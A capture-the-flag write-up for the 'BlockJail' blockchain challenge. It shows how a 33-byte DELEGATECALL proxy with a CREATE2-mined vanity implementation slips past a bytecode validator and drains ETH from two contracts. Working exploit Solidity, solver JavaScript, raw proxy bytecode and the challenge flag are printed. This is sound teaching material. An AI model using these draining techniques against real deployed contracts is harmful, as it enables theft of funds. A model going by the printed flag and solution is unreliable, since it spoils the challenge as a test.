# BlockJail

**Category:** Blockchain · **Points:** 500 · **Solves at capture:** 0 · **Flag:** `COMPFEST18{I_guess_bro_here_is_relatively_secure_mirror_flag_you_have_searched_for_0f95fd47}`

## Challenge Description

> Lets infiltrate the palace again!

Two contracts, a ruthless size and opcode restriction on what can register as an agent, and a hidden `PalaceVault` whose source was intentionally withheld. First blood.

---

## Initial Analysis

The challenge ships two visible source files: `Setup.sol` and `BlockJail.sol`. `PalaceVault.sol` is intentionally absent — its bytecode lives on-chain but the source is not given.

**`Setup.sol` — the win condition:**

```solidity
function isSolved() external view returns (bool) {
    return TARGET.pathOpened()
        && address(TARGET).balance == 0
        && PalaceVault(PALACE).isSolved();
}
```

Three conditions must all be true simultaneously:

1. `BlockJail.pathOpened()` is `true`.
2. `BlockJail`'s ETH balance is zero.
3. The hidden `PalaceVault` reports it is solved.

The constructor splits the deployment ETH evenly: half to `BlockJail`, half to `PalaceVault`. We need to drain both.

**`BlockJail.sol` — the agent jail:**

The contract exposes `openPath()`, `stealHeart()`, and `infiltrate(card)`, all gated behind `onlyAgent`. To become the agent, a contract must pass `enter()`:

```solidity
function enter() external {
    if (agent != address(0) || msg.sender.code.length == 0) revert InvalidAgent();
    _validateAgentRuntime(msg.sender);
    agent = msg.sender;
    beneficiary = tx.origin;
}
```

EOAs (ordinary wallets) are rejected outright — `msg.sender` must have code. The hard part is `_validateAgentRuntime`, which scans every byte of the caller's deployed runtime and enforces:

- **Size:** at most 36 bytes (`MAX_AGENT_SIZE = 36`).
- **Opcodes:** only a small whitelist — `STOP`, `CALLDATASIZE`, `CALLDATACOPY`, `RETURNDATASIZE`, `RETURNDATACOPY`, `POP`, `GAS`, `PUSH0`, `RETURN`, `DELEGATECALL`, `REVERT`, and the `DUP`/`SWAP` family.
- **Delegate count:** exactly one `DELEGATECALL` (`0xf4`).
- **Vanity implementation:** any PUSH opcode whose operand fits in 144 bits (`<= type(uint144).max`) and whose address has deployed code must be present for the `hasVanityImplementation` flag to be set.

That last rule is the key constraint: an Ethereum address is 160 bits. To fit in 144 bits its top 16 bits must be zero, meaning the address must start with `0x0000`. A standard `PUSH20 <address>` proxy embeds a full 20-byte address — that would be 160 bits and would not satisfy the check. We need a `PUSH18` that embeds only 18 bytes.

---

## The Vulnerability / Core Concept

The challenge is built around one fundamental property of `DELEGATECALL`:

> `DELEGATECALL` runs another contract's code but preserves the **caller's address and storage context**. From `BlockJail`'s perspective, `msg.sender` is always the tiny agent — regardless of what the implementation contract does.

The restriction (`_validateAgentRuntime`) is only ever applied to the tiny proxy contract that registers as the agent. The implementation contract it delegates to is **never validated**. That implementation can contain arbitrary, normal Solidity.

The attack structure is:

```
wallet  →  tiny 33-byte agent  →  DELEGATECALL  →  AgentImplementation
                                                          │
                                                          ├─ TARGET.enter()    (msg.sender = agent ✓)
                                                          ├─ TARGET.openPath() (msg.sender = agent ✓)
                                                          ├─ TARGET.stealHeart()
                                                          └─ TARGET.infiltrate(card)
```

The validator sees 33 bytes of legal opcodes and a single `DELEGATECALL`. The implementation executes the full exploit inside the agent's identity.

**The second constraint: the vanity address requirement**

Because the implementation address must fit in 144 bits (i.e., start with `0x0000`), we cannot use a randomly deployed contract. We need to mine a deployment address with two leading zero bytes.

CREATE2 lets us do exactly this. The deployment address is deterministic:

```
keccak256(0xff || deployer || salt || keccak256(init_code))
```

By sweeping the `salt` we can search offline until the resulting address starts with `0x0000`. On average this takes ~65,536 tries (2^16). In our run it took 27,147 attempts and produced:

```
0x00001F207F2b85c0c71B2effca8eB5aA06B6d592
```

**The hidden PalaceVault — reversing from bytecode**

Since `PalaceVault.sol` was not provided, we fetched its runtime via `eth_getCode` and reconstructed the logic from storage access patterns and function selectors. Key findings:

| Slot | Contents |
|---|---|
| 0 | success/heart flag |
| 1 | infiltration busy flag |
| 2 | guard mapping: `mapping[TARGET] = 1` initially |
| 3 | current route number |
| 4–8 | the five card bytes |

`beginInfiltration(bytes)` accepts only calls from `BlockJail`, requires a 5-byte card, stores the bytes in slots 4–8, and starts a route interpreter at route `2`.

| Route | Behavior |
|---|---|
| `0` | Requires slot 0 set and `mapping[TARGET] == 0`; sends all ETH to `tx.origin`; jumps to `card[4]` |
| `1` | Jumps to route `4` (the success exit) |
| `2` | Sets `storage[card[0]] = card[1]`; jumps to `card[2]` |
| `3` | Requires slot 0 set; clears `mapping[TARGET]`; jumps to `card[3]` |

Route `4` is the final check: slot 0 must be nonzero, `mapping[TARGET]` must be zero, and the Palace balance must be zero. Fail any one and the whole call reverts.

The winning card is `0x0001030001`:

```
card[0]=0x00  card[1]=0x01  card[2]=0x03  card[3]=0x00  card[4]=0x01

Route 2:  storage[0] = 1        (sets the heart/success flag)
           → card[2] = 3
Route 3:  clear mapping[TARGET]
           → card[3] = 0
Route 0:  drain Palace ETH to tx.origin
           → card[4] = 1
Route 1:  → route 4 (success exit)
```

Execution path: **2 → 3 → 0 → 1 → 4**.

---

## Exploitation

### Step 1 — Write `AgentImplementation` (`Exploit.sol`)

The implementation has no size restriction. It calls all four agent-gated functions in sequence. A `fallback` is used instead of a named function because the tiny proxy sends empty calldata — nothing to route.

```solidity
contract AgentImplementation {
    IBlockJail private immutable TARGET;

    constructor(address target) {
        TARGET = IBlockJail(target);
    }

    fallback() external payable {
        TARGET.enter();
        TARGET.openPath();
        TARGET.stealHeart();
        // Palace route path: 2 -> 3 -> 0 -> 1 -> 4
        TARGET.infiltrate(hex"0001030001");
    }
}
```

Full source: `Exploit.sol`.

### Step 2 — Mine the vanity CREATE2 address

`solve.js` compiles `AgentImplementation` with the live `TARGET` address baked in as an immutable, hashes the init code, then increments a `salt` until the resulting CREATE2 address starts with `0x0000`:

```js
for (let i = 0n; ; i++) {
    salt = ethers.zeroPadValue(ethers.toBeHex(i), 32);
    impl = ethers.getCreate2Address(CREATE2_FACTORY, salt, initHash);
    if (impl.toLowerCase().startsWith('0x0000')) {
        console.log(`mined salt=${i} implementation=${impl}`);
        break;
    }
}
```

The deterministic CREATE2 factory at `0x4e59b44847b379578588920cA78FbF26c0B4956C` is pre-deployed on the challenge chain. We send it `salt || initcode` in a single transaction to deploy the implementation at the mined address.

### Step 3 — Build the 33-byte agent runtime by hand

A standard minimal proxy is ~45 bytes — too large. We strip it down. Since the implementation uses a `fallback` and needs no calldata, we skip all calldata forwarding logic:

```
5f 5f 5f 5f        PUSH0 x4   — zeros for retOffset, retSize, argsOffset, argsSize
71 <18 bytes>      PUSH18     — the vanity implementation address (144 bits, fits the validator)
5a                 GAS        — gas forwarded
f4                 DELEGATECALL
50                 POP        — discard success flag
3d 5f 5f 3e        RETURNDATASIZE PUSH0 PUSH0 RETURNDATACOPY
3d 5f f3           RETURNDATASIZE PUSH0 RETURN
```

With the mined address stripped of its leading `0x0000`:

```
runtime = '5f5f5f5f71' + impl.slice(6) + '5af4503d5f5f3e3d5ff3'
```

Total: **33 bytes** — under the 36-byte cap. Exactly one `DELEGATECALL`. The `PUSH18` operand is ≤ `type(uint144).max` and points to deployed code. All opcodes are on the whitelist. The validator passes.

The creation code that deploys exactly this 33-byte runtime:

```js
const creation = '0x6021600c60003960216000f3' + runtime.slice(2);
```

`0x21` is 33 in hex. This tiny constructor copies the following 33 bytes into memory and returns them. The jail validates only the deployed runtime, not the constructor code — so there are no restrictions on the constructor itself.

### Step 4 — Trigger the exploit

With the agent deployed, a single call with empty calldata kicks off the entire chain:

```js
const attackTx = await wallet.sendTransaction({to: agent, data: '0x', gasLimit: 5000000});
```

The tiny proxy `DELEGATECALL`s the implementation. The implementation, running as the agent, calls:

1. `TARGET.enter()` — registers the tiny agent; sets `beneficiary = tx.origin` (our wallet).
2. `TARGET.openPath()` — sets `pathOpened = true`.
3. `TARGET.stealHeart()` — sends all of `BlockJail`'s ETH to `beneficiary`.
4. `TARGET.infiltrate(hex"0001030001")` — relays the winning card to `PalaceVault`, which executes the `2→3→0→1→4` route, drains its own ETH to `tx.origin`, and marks itself solved.

Full solve script: `solve.js`.

---

## Key Commands / Payloads

**Install dependencies and run the solver:**

```bash
npm install ethers@6 solc@0.8.30
node solve.js
```

**Winning PalaceVault card:**

```
0x0001030001
```

**Mined agent runtime (33 bytes):**

```
5f5f5f5f71<18-byte-vanity-address>5af4503d5f5f3e3d5ff3
```

**Example with the actual mined address:**

```
0x5f5f5f5f711f207f2b85c0c71b2effca8eb5aa06b6d5925af4503d5f5f3e3d5ff3
```

**Expected terminal output:**

```
mined salt=27147 implementation=0x00001F207F2b85c0c71B2effca8eB5aA06B6d592 in ~800ms
implementation deployment: 0x...
agent deployment: 0x...
attack status/gas: 1 ...
pathOpened: true
target balance: 0
palace balance: 0
SOLVED: true
```

---

## Flag

```
COMPFEST18{I_guess_bro_here_is_relatively_secure_mirror_flag_you_have_searched_for_0f95fd47}
```

---

## Key Takeaways

- **`DELEGATECALL` is an escape hatch from code restrictions.** `_validateAgentRuntime` only ever sees the proxy. Whatever the proxy delegates to is completely unrestricted. If you can register a proxy as the privileged party, you bypass the validation entirely.

- **Removing features shrinks bytecode dramatically.** A standard minimal proxy is ~45 bytes because it forwards calldata. We needed no calldata forwarding, so we dropped it and hit 33 bytes — well under the 36-byte limit. When you're up against a size constraint, ask what the proxy actually needs to do, not what a general-purpose proxy does.

- **CREATE2 makes small vanity addresses practical.** A 2-byte (16-bit) prefix requirement averages ~65k attempts. That's under a second on any modern CPU. The salt search is entirely offline — no on-chain transactions until you have the address you want. Vanity address requirements are a creative gating mechanism, but 16 bits is not a serious security property.

- **Missing source code is an inconvenience, not a blocker.** `PalaceVault` was intentionally hidden, but `eth_getCode` gives you the runtime. Function selectors, storage slot access patterns, and control flow are enough to reconstruct the logic. This is a realistic skill — not every contract you interact with in the wild has verified source on Etherscan.

- **`tx.origin` should never be used for authorization.** Here it is only used as a payout destination (`beneficiary = tx.origin`), which is safe in context. But using `tx.origin` for access control is a classic Solidity footgun — any contract in a call chain can manipulate it. Know the difference.
